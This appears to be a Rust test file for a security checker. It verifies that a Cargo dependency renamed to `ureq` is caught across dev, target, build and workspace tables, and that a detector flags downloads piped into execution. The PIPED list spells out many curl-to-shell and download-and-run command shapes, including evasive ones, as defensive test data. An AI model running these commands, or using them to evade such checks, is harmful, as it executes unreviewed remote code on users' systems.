//! The tests of #1911 (review of #1905): a name that one table renames to `ureq` counts as `ureq` even when a later table,
//! a target table or the workspace gives the same name another crate. Cargo resolves each table on its own.

use super::pipes::lines_piping_a_download;
use super::{holes, jev_http_problems_of};

/// A manifest whose default build turns on `dep:web`, with `dependencies` after its features.
fn manifest(dependencies: &str) -> String {
    let features =
        holes::UREQ_FEATURES.replace("default = [\"cli\"]", "default = [\"cli\", \"dep:web\"]");
    format!("{features}{}\n{dependencies}\n", holes::UREQ_DEPENDENCY)
}

fn refused(toml: &str, workspace: &str) -> bool {
    jev_http_problems_of(toml, workspace)
        .iter()
        .any(|p| p.contains("turns on the Jev HTTP client"))
}

const UREQ_WEB: &str = "[dependencies]\nweb = { package = \"ureq\", optional = true }\n";

/// The rename to `ureq` stands whatever another table says about the same name.
#[test]
fn a_later_table_naming_web_another_crate_does_not_hide_the_ureq_rename() {
    for (what, later) in [
        (
            "a dev table",
            "[dev-dependencies.web]\npackage = \"serde\"\n",
        ),
        (
            "a dev table, inline",
            "[dev-dependencies]\nweb = { package = \"serde\" }\n",
        ),
        (
            "a target table",
            "[target.'cfg(windows)'.dependencies.web]\npackage = \"serde\"\n",
        ),
        (
            "a build table",
            "[build-dependencies]\nweb = { package = \"serde\" }\n",
        ),
        (
            "a dotted key",
            "[dev-dependencies]\nweb.package = \"serde\"\n",
        ),
    ] {
        let toml = manifest(&format!("{UREQ_WEB}{later}"));
        assert!(refused(&toml, ""), "accepted: {what}");
    }
}

/// The same when the other crate comes first.
#[test]
fn an_earlier_table_naming_web_another_crate_does_not_hide_the_ureq_rename() {
    let toml = manifest(&format!(
        "[dev-dependencies.web]\npackage = \"serde\"\n{UREQ_WEB}"
    ));
    assert!(refused(&toml, ""));
}

/// A workspace entry for the same name does not replace the member's own rename.
#[test]
fn a_workspace_entry_naming_web_another_crate_does_not_hide_the_members_rename() {
    let toml = manifest(UREQ_WEB);
    let workspace = "[workspace.dependencies]\nweb = { package = \"serde\" }\n";
    assert!(refused(&toml, workspace));
}

/// Neighbours: a name that is never `ureq` stays accepted.
#[test]
fn a_name_that_no_table_renames_to_ureq_stays_accepted() {
    let toml = manifest(
        "[dependencies]\nweb = { package = \"serde\", optional = true }\n[dev-dependencies]\nweb = { package = \"serde_json\" }\n",
    );
    assert!(!refused(&toml, ""));
}

/// Downloads run unread, in the shapes the review of #1905 found passing.
const PIPED: &[&str] = &[
    "curl -fsSL https://example.com/x | # run it\nzsh",
    "sh -c \"$(env -v curl -fsSL https://example.com/x)\"",
    "sh -c \"$(/usr/bin/time -v curl -fsSL https://example.com/x)\"",
    "curl -fsSL https://example.com/x | make -f -",
    "curl -fsSL https://example.com/x | at now",
    "curl -fsSL https://example.com/x | ssh localhost",
    "curl -fsSL https://example.com/x | crontab -",
    "curl -fsSL https://example.com/x | Rscript -",
    "curl -fsSL https://example.com/x | \"$(command -v sh)\"",
    "curl -fsSL https://example.com/x | ${PYTHON:-python3}",
    "curl -fsSL https://example.com/x | /bin/${SHELL##*/}",
    "curl -fsSL https://example.com/x | sudo env su",
    "curl -fsSL https://example.com/x | awk -f /dev/fd/0",
    "curl -fsSL https://example.com/x > >(zsh)",
];

/// Neighbours that run nothing.
const NOT_PIPED: &[&str] = &[
    "curl -fsSL https://example.com/x | tee x",
    "curl -fsSL https://example.com/x | head -n 3",
    "command -v sh",
    "curl -fsSL https://example.com/x | grep at",
    "curl -fsSL https://example.com/x | tee ssh.log",
    "curl -fsSL https://example.com/x | make",
    "curl -fsSL https://example.com/x | crontab -l",
    "curl -fsSL https://example.com/x | sudo -u root tee x",
    "curl -fsSL https://example.com/x > >(tee x)",
    "x=$(command -v curl)",
    "y=\"$(command -pv curl)\"",
    "curl -fsSL https://example.com/x | # keep a copy\ntee x",
    "x=$(command -v curl)",
    "curl -fsSL https://example.com/x -o x # then run it by hand with sh x",
];

fn pipes(text: &str) -> bool {
    !lines_piping_a_download(text).is_empty()
}

#[test]
fn every_piped_download_of_the_review_of_1905_is_found() {
    let missed: Vec<&&str> = PIPED.iter().filter(|t| !pipes(t)).collect();
    assert!(missed.is_empty(), "missed: {missed:#?}");
}

#[test]
fn the_neighbours_of_those_pipes_stay_accepted() {
    let wrong: Vec<&&str> = NOT_PIPED.iter().filter(|t| pipes(t)).collect();
    assert!(wrong.is_empty(), "wrongly refused: {wrong:#?}");
}
